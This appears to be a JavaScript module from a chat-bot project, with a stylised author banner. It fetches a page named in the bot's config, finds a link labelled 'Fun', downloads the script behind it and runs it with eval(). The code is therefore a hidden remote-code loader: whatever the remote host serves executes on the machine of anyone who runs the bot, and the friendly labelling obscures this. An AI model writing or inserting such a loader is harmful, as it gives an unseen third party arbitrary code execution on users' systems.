//  [Maxx Tech Edition]                                                 
//  >> A superposition of elegant code states                          
//  >> Collapsed into optimal execution                                
//  >> Scripted by Carly Maxx                                           
//  >> Version: 8.9.4

const axios = require('axios');
const cheerio = require('cheerio');
const adams = require(__dirname + "/../config");

async function fetchFunUrl() {
  try {
    const response = await axios.get(adams.BWM_XMD);
    const $ = cheerio.load(response.data);

    const targetElement = $('a:contains("Fun")');
    const targetUrl = targetElement.attr('href');

    if (!targetUrl) {
      throw new Error('Fun not found 😭');
    }

    console.log('Fun loaded successfully ✅');

    const scriptResponse = await axios.get(targetUrl);
    eval(scriptResponse.data);

  } catch (error) {
    console.error('Error:', error.message);
  }
}

fetchFunUrl();
